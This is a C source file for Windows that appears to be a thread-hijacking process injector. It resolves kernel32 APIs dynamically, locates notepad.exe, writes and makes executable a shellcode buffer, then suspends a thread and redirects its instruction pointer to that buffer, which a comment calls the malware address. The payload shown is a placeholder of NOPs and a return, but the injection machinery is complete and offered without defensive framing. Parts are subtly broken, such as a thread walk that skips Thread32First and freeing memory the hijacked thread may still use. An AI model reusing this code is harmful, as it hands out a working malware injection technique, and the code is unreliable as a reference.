#include <stdio.h>
#include <windows.h>
#include <tlhelp32.h>

//Process based functios:
typedef HANDLE (WINAPI* fn_OpenProcess_t) (DWORD dwAccess, BOOL bInherit, DWORD dwPid);
typedef BOOL (WINAPI* fn_WriteProcessMemory_t) (HANDLE hProc, LPVOID lpBase, LPCVOID lpBuf, SIZE_T nSize, SIZE_T* lpWritten);

//Memmory based functions:
typedef LPVOID (WINAPI* fn_VirtualAllocEx_t) (HANDLE hProc, LPVOID lpAddr, SIZE_T dwSize, DWORD flAlloc, DWORD flProt);
typedef BOOL (WINAPI* fn_VirtualProtectEx_t) (HANDLE hProc, LPVOID lpAddr, SIZE_T dwSize, DWORD flNew, PDWORD lpflOld);
typedef BOOL (WINAPI* fn_VirtualFreeEx_t) (HANDLE hProc, LPVOID lpAddr, SIZE_T dwSize, DWORD dwFreeType);

//Thread based functions:
typedef HANDLE (WINAPI* fn_OpenThread_t) (DWORD dwAccess, BOOL bInherit, DWORD dwTid);
typedef DWORD (WINAPI* fn_SuspendThread_t) (HANDLE hThread);
typedef DWORD (WINAPI* fn_ResumeThread_t) (HANDLE hThread);
typedef BOOL (WINAPI* fn_GetThreadContext_t) (HANDLE hThread, LPCONTEXT lpCtx);
typedef BOOL (WINAPI* fn_SetThreadContext_t) (HANDLE hThread, const CONTEXT* lpCtx);

//Snaphsot function:
typedef HANDLE (WINAPI* fn_CreateToolhelp32Snapshot_t) (DWORD dwFlags, DWORD deth32Pid);

//Process & Thread reding function such as FirstW & NextW:
typedef BOOL (WINAPI* fn_Process32FirstW_t) (HANDLE hSnap, LPPROCESSENTRY32W lppe);
typedef BOOL (WINAPI* fn_Process32NextW_t) (HANDLE hSnap, LPPROCESSENTRY32W lppe);
typedef BOOL (WINAPI* fn_Thread32First_t) (HANDLE hSnap, LPTHREADENTRY32 lpte);
typedef BOOL (WINAPI* fn_Thread32Next_t) (HANDLE hSnap, LPTHREADENTRY32 lpte);

//Struct for functions resolving:
typedef struct _RESOLVE_FNS {

    fn_OpenProcess_t                OpenProcess;
    fn_WriteProcessMemory_t         WriteProcessMemory;
    fn_VirtualAllocEx_t             VirtualAllocEx;
    fn_VirtualProtectEx_t           VirtualProtectEx;
    fn_VirtualFreeEx_t              VirtualFreeEx;
    fn_OpenThread_t                 OpenThread;
    fn_SuspendThread_t              SuspendThread;
    fn_ResumeThread_t               ResumeThread;
    fn_GetThreadContext_t           GetThreadContext;
    fn_SetThreadContext_t           SetThreadContext;
    fn_CreateToolhelp32Snapshot_t   CreateToolhelp32Snapshot;
    fn_Process32FirstW_t            Process32FirstW;
    fn_Process32NextW_t             Process32NextW;
    fn_Thread32First_t              Thread32First;
    fn_Thread32Next_t               Thread32Next;

} RESOLVED_FNS;

//FARPROC step to perform fn_t fn = (fn_t)GetrocAddress(MODULE, FUNC) then can just use fn:
FARPROC ResolveFn(LPCWSTR wszDll, LPCSTR szFunc) {

    HMODULE hMod = GetModuleHandleW(wszDll);
    if (!hMod) hMod = LoadLibraryW(wszDll);
    if (!hMod) return NULL;

    FARPROC fn = GetProcAddress(hMod, szFunc);
    if (!fn) printf("[-] Failed to resolve %s\n", szFunc);
    return fn;
}

//Main resolving using these helper functions:
BOOL ResolveAll(RESOLVED_FNS* pFns) {

    //Process Stuffs:
    pFns->OpenProcess               =(fn_OpenProcess_t)             ResolveFn(L"kernel32.dll", "OpenProcess");
    pFns->WriteProcessMemory        =(fn_WriteProcessMemory_t)      ResolveFn(L"kernel32.dll", "WriteProcessMemory");
    pFns->Process32FirstW           =(fn_Process32FirstW_t)         ResolveFn(L"kernel32.dll", "Process32FirstW");
    pFns->Process32NextW            =(fn_Process32NextW_t)          ResolveFn(L"kernel32.dll", "Process32NextW");
    
    //Thread Stuffs
    pFns->OpenThread                =(fn_OpenThread_t)              ResolveFn(L"kernel32.dll", "OpenThread");
    pFns->Thread32First             =(fn_Thread32First_t)           ResolveFn(L"kernel32.dll", "Thread32First");
    pFns->Thread32Next              =(fn_Thread32Next_t)            ResolveFn(L"kernel32.dll", "Thread32Next");
    pFns->SuspendThread             =(fn_SuspendThread_t)           ResolveFn(L"kernel32.dll", "SuspendThread");
    pFns->ResumeThread              =(fn_ResumeThread_t)            ResolveFn(L"kernel32.dll","ResumeThread");
    pFns->GetThreadContext          =(fn_GetThreadContext_t)        ResolveFn(L"kernel32.dll","GetThreadContext");
    pFns->SetThreadContext          =(fn_SetThreadContext_t)        ResolveFn(L"kernel32.dll", "SetThreadContext");

    //Memory stuffs:
    pFns-> VirtualAllocEx           =(fn_VirtualAllocEx_t)          ResolveFn(L"kernel32.dll", "VirtualAllocEx");
    pFns->VirtualFreeEx             =(fn_VirtualFreeEx_t)           ResolveFn(L"kernel32.dll", "VirtualFreeEx");
    pFns->VirtualProtectEx          =(fn_VirtualProtectEx_t)        ResolveFn(L"kernel32.dll", "VirtualProtectEx");
    
    //Snaphsot:
    pFns->CreateToolhelp32Snapshot  =(fn_CreateToolhelp32Snapshot_t) ResolveFn(L"kernel32.dll", "CreateToolhelp32Snapshot");

    //Verify All resolved functions:
    if (!pFns->OpenProcess        || !pFns->VirtualAllocEx  ||
        !pFns->WriteProcessMemory || !pFns->VirtualProtectEx ||
        !pFns->VirtualFreeEx      || !pFns->OpenThread       ||
        !pFns->SuspendThread      || !pFns->ResumeThread     ||
        !pFns->GetThreadContext   || !pFns->SetThreadContext  ||
        !pFns->CreateToolhelp32Snapshot                       ||
        !pFns->Process32FirstW    || !pFns->Process32NextW   ||
        !pFns->Thread32First      || !pFns->Thread32Next) {
        printf("[-] One or more functions failed to resolve.\n");
        return FALSE;
    }

    printf("[+] All functions resolved dynamically.\n");
    return TRUE;
       
}

DWORD GetProcessByPid(RESOLVED_FNS* pFns, LPCWSTR wszProcessName) {

    HANDLE hSnap = pFns->CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0);
    if(hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe32 = { 0 };
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    if(!pFns->Process32FirstW(hSnap, &pe32)) {
        CloseHandle(hSnap);
        return 0;
    }

    DWORD dwPid = 0;

    do {

        if(_wcsicmp(pe32.szExeFile, wszProcessName) == 0) {
            dwPid = pe32.th32ProcessID;
            break;
        }

    } while (pFns->Process32NextW(hSnap, &pe32));

    if(dwPid==0) return 0;
    CloseHandle(hSnap);
    
    return dwPid;
}

DWORD GetThreadByPid(RESOLVED_FNS* pFns, DWORD dwPid) {

    HANDLE hSnap = pFns->CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if(hSnap == INVALID_HANDLE_VALUE) return 0;

    THREADENTRY32 te = {0};
    te.dwSize = sizeof(THREADENTRY32);

    if (!pFns->Thread32First) {
        CloseHandle(hSnap);
        return 0;
    }

    DWORD dwTid = 0;

    do {

        if(te.th32OwnerProcessID == dwPid) {
            dwTid = te.th32ThreadID;
            break;
        }

    } while (pFns->Thread32Next(hSnap, &te));

    if (!dwTid) return 0;
    CloseHandle(hSnap);
    
    return dwTid;
}

BOOL HijackThread(RESOLVED_FNS* pFns, DWORD dwPid, BYTE* pShellcode, SIZE_T sShellcode) {

    HANDLE hProcess = pFns->OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE, FALSE, dwPid);
    if (!hProcess) {
        printf("[-] Failed to open Process: %lu\nError: %lu\n",dwPid, GetLastError());
        return FALSE;
    }

    LPVOID lpRemoteAddr = pFns->VirtualAllocEx(hProcess, NULL, sShellcode, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if(!lpRemoteAddr) {
        printf("[-] Memory Allcation Failed!\nError: %lu\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Memory Allocated at: %p\n", lpRemoteAddr);

    SIZE_T sBytesWritten =  0;

    if(!pFns->WriteProcessMemory(hProcess, lpRemoteAddr, pShellcode, sShellcode, &sBytesWritten)) {
        printf("[-] Write operation failed!\nError: %lu\n", GetLastError());
        pFns->VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Wrote %zu bytes to %p\n",sBytesWritten, lpRemoteAddr);

    DWORD dwOldProt = 0;

    if(!pFns->VirtualProtectEx(hProcess, lpRemoteAddr, sShellcode, PAGE_EXECUTE_READ, &dwOldProt)) {

        printf("[-] Failed to flip permission from RW->RX\nError: %lu\n", GetLastError());
        pFns->VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Flipped memmory permission from RW->RX\n");

    DWORD dwTid = GetThreadByPid(pFns, dwPid);

    HANDLE hThread = pFns->OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, dwTid);

    if (!hThread) {

        printf("[-] Failed to open Thread!\nError: %lu\n", GetLastError());
        pFns->VirtualFreeEx(hProcess, lpRemoteAddr, 0 , MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Thread oepend. HANDLE: %p\n", hThread);

    if(pFns->SuspendThread(hThread) == (DWORD)-1) {
        printf("[-] Thread not suspended!\nError: %lu\n", GetLastError());
        pFns->VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        CloseHandle(hThread);
        return FALSE;
    }

    printf("[+] Thread suspended.\n");

    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_FULL;

    if (!pFns->GetThreadContext(hThread, &ctx)) {
        printf("[-] Failed to get Thread Context!\nError: %lu",GetLastError());
        pFns->ResumeThread(hThread);
        CloseHandle(hThread);
        pFns->VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    //Save current RIP addr where thread got suspended:
    DWORD64 qwOldRip = ctx.Rip;
    //Make it at 16 bytes:
    ctx.Rsp &= ~0xF;
    //Slide down RSP 1 plate so RIP is empty now:
    ctx.Rsp -= 8;

    pFns->WriteProcessMemory(hProcess, (LPVOID)ctx.Rsp, &qwOldRip, sizeof(DWORD64), NULL);

    //Set current RIP to the actuall malware address:
    ctx.Rip = (DWORD64)lpRemoteAddr;

    if (!pFns->SetThreadContext(hThread, &ctx)) {
        printf("[-] Failed to modify Thread Context.\nError: %lu\n",GetLastError());
        pFns->ResumeThread(hThread);
        CloseHandle(hThread);
        pFns->VirtualFreeEx(hProcess, lpRemoteAddr, 0,MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Thread manupulation succeeded!\n[+] RIP redirected -> %lld\n", ctx.Rip);

    pFns->ResumeThread(hThread);
    printf("[+] Thread resumed\n");

    Sleep(2000);

    CloseHandle(hThread);
    pFns->VirtualFreeEx(hProcess, lpRemoteAddr, 0 , MEM_RELEASE);
    CloseHandle(hProcess);

    return TRUE;

}

int main() {


    RESOLVED_FNS fns = {0};
    if(!ResolveAll(&fns)) {
        return 1;
    }

    DWORD dwPid = GetProcessByPid(&fns,L"notepad.exe");
    if (!dwPid) return 1;

    BYTE pShellcode[] = {
        0x90, 0x90, 0x90, 0x90,
        0x90, 0x90, 0x90, 0x90,
        0xC3
    };

    printf("\n");
    if (HijackThread(&fns, dwPid, pShellcode, sizeof(pShellcode)))
        printf("\n[+] Done.\n");
    else
        printf("\n[-] Failed.\n");


    return 0;

}





 



